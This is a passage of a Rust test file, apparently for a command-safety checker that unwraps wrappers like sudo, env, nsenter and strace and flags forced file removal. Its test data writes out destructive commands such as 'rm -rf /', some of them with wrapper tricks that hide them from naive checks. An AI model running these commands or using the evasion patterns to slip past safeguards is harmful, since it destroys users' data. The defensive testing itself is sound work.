        assert!(rust_keys.insert(w), "duplicate wrapper in Rust WRAPPER_NAMES: {w}");
        assert!(is_wrapper(w), "is_wrapper({w}) must be true");
    }
    assert_eq!(rust_keys.len(), 26, "expected curated 26 wrappers in WRAPPER_NAMES");
}

#[test]
fn unwrap_info_reports_index_name_wrapped_and_uncertainty() {
    let direct = unwrap_info(&["git", "status"].map(str::to_string));
    assert_eq!(
        direct,
        UnwrapInfo {
            argv: vec!["git".into(), "status".into()],
            command_index: 1,
            command_name: Some("git".into()),
            wrapped: false,
            uncertain: false,
        }
    );

    let sudo_curl = unwrap_info(&["sudo", "-u", "root", "/usr/bin/curl", "-u", "a:b"].map(str::to_string));
    assert_eq!(
        sudo_curl,
        UnwrapInfo {
            argv: vec!["/usr/bin/curl".into(), "-u".into(), "a:b".into()],
            command_index: 4,
            command_name: Some("curl".into()),
            wrapped: true,
            uncertain: false,
        }
    );

    let query = unwrap_info(&["command", "-v", "git"].map(str::to_string));
    assert_eq!(
        query,
        UnwrapInfo {
            argv: vec!["command".into(), "-v".into(), "git".into()],
            command_index: 1,
            command_name: Some("command".into()),
            wrapped: true,
            uncertain: false,
        }
    );

    let nice_num = unwrap_info(&["nice", "-10", "ls"].map(str::to_string));
    assert_eq!(
        nice_num,
        UnwrapInfo {
            argv: vec!["ls".into()],
            command_index: 3,
            command_name: Some("ls".into()),
            wrapped: true,
            uncertain: false,
        }
    );

    let env_split = unwrap_info(&["env", "-S", r"rm\_-rf\_victim"].map(str::to_string));
    assert_eq!(env_split.argv, vec!["rm", "-rf", "victim"]);
    assert_eq!(env_split.command_index, 1);
    assert_eq!(env_split.command_name.as_deref(), Some("rm"));
    assert!(env_split.wrapped);
    assert!(env_split.uncertain);

    let su_cmd = unwrap_info(&["su", "-c", "rm -rf victim", "nobody"].map(str::to_string));
    assert_eq!(su_cmd.argv, vec!["sh", "-c", "rm -rf victim"]);
    assert_eq!(su_cmd.command_index, 1);
    assert_eq!(su_cmd.command_name.as_deref(), Some("sh"));
    assert!(su_cmd.wrapped);
    assert!(su_cmd.uncertain);

    let unknown_flag = unwrap_info(&["sudo", "--bogus-flag", "git", "status"].map(str::to_string));
    assert!(unknown_flag.wrapped);
    assert!(unknown_flag.uncertain);

    let env_unknown_short = unwrap_info(&["env", "-Z", "ls"].map(str::to_string));
    assert!(env_unknown_short.wrapped);
    assert!(env_unknown_short.uncertain);

    let xargs_unknown_short = unwrap_info(&["xargs", "-Z", "ls"].map(str::to_string));
    assert!(xargs_unknown_short.wrapped);
    assert!(xargs_unknown_short.uncertain);

    let eight_hops = unwrap_info(&["env"; 8].into_iter().chain(["ls"]).map(str::to_string).collect::<Vec<_>>());
    assert!(eight_hops.wrapped);
    assert!(eight_hops.uncertain);

    let bare_wrapper = unwrap_info(&["sudo"].map(str::to_string));
    assert!(bare_wrapper.wrapped);
    assert!(bare_wrapper.uncertain);

    let builtin_eval = unwrap_info(&["builtin", "eval", "rm -rf victim"].map(str::to_string));
    assert_eq!(builtin_eval.command_index, 2);
    assert_eq!(builtin_eval.command_name.as_deref(), Some("eval"));
    assert!(builtin_eval.wrapped);
    assert!(builtin_eval.uncertain);

    let builtin_cmds = [
        "builtin command rm -rf victim",
        "builtin exec rm -rf victim",
        "builtin eval 'rm -rf victim'",
        "builtin -- eval 'rm -rf victim'",
        "command builtin exec rm -rf victim",
        "chroot / rm -rf victim",
        "setsid rm -rf victim",
        "flock -nx /tmp/lk rm -rf victim",
        "ionice -c 3 rm -rf victim",
        "watch -n 1 'rm -rf victim'",
    ];
    for cmd in builtin_cmds {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm: {cmd}");
    }
}

#[test]
fn wrapper_unwrapping_parity_for_process_wrappers() {
    for cmd in [
        "strace rm -rf /",
        "strace -f -o /tmp/trace.log -e trace=file rm -rf /",
        "strace -p 1234 rm -rf /",
        "strace --quiet --output=/tmp/t rm -rf /",
        "strace --trace openat --output /tmp/t rm -rf /",
        "ltrace rm -rf /",
        "ltrace -f -o /tmp/l.log -e malloc rm -rf /",
        "ltrace --output /tmp/l.log rm -rf /",
        "nsenter -t 1 -m rm -rf /",
        "nsenter --all -t 1 rm -rf /",
        "nsenter -t 1 --mount=/proc/1/ns/mnt --wd=/tmp rm -rf /",
        "nsenter -t 1 --mount rm -rf /",
        "unshare -r rm -rf /",
        "unshare -f --mount --pid -R /tmp rm -rf /",
        "unshare --user --map-root-user --mount-proc rm -rf /",
        "taskset -c 0 rm -rf /",
        "taskset 0x1 rm -rf /",
        "taskset -ac 0,1 rm -rf /",
        "taskset --cpu-list 0-3 rm -rf /",
        "taskset -- 0x1 rm -rf /",
        "rlwrap rm -rf /",
        "rlwrap -a -H /tmp/hist -f /tmp/comp rm -rf /",
        "rlwrap --always-readline --history-filename /tmp/hist rm -rf /",
    ] {
        assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm: {cmd}");
    }

    for benign in [
        "strace ls",
        "strace -p 1234",
        "ltrace ls",
        "ltrace -p 1234",
        "taskset -p 1234",
        "taskset -pc 0,1 1234",
        "taskset -p 0x1 1234",
        "taskset -c 0 ls",
        "nsenter -t 1 -m ls",
        "unshare -r ls",
        "rlwrap cat",
    ] {
        assert_eq!(dangerous(benign, false, false), None, "expected benign None: {benign}");
    }

    assert_eq!(
        unwrap_info(&["strace", "-e", "trace=file", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 4,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );
    assert_eq!(
        unwrap_info(&["ltrace", "-o", "/tmp/l", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 4,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );
    assert_eq!(
        unwrap_info(&["nsenter", "-t", "1", "-m", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 5,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );
    assert_eq!(
        unwrap_info(&["unshare", "-r", "-w", "/tmp", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 5,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );
    assert_eq!(
        unwrap_info(&["taskset", "-c", "0", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 4,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );
    assert_eq!(
        unwrap_info(&["taskset", "0x1", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 3,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );
    let taskset_pid = unwrap_info(&["taskset", "-p", "1234"].map(str::to_string));
    assert_eq!(taskset_pid.argv, vec!["taskset", "-p", "1234"]);
    assert!(taskset_pid.wrapped);
    assert!(taskset_pid.uncertain);

    assert_eq!(
        unwrap_info(&["rlwrap", "-H", "/tmp/h", "rm", "-rf", "/"].map(str::to_string)),
        UnwrapInfo {
            argv: vec!["rm".into(), "-rf".into(), "/".into()],
            command_index: 4,
            command_name: Some("rm".into()),
            wrapped: true,
            uncertain: false,
        }
    );

    // `expect` is a Tcl interpreter, not a command-prefix wrapper.
    let expect_cmd = unwrap_info(&["expect", "-c", "spawn ls"].map(str::to_string));
    assert!(!expect_cmd.wrapped);
    assert_eq!(expect_cmd.command_name.as_deref(), Some("expect"));
}
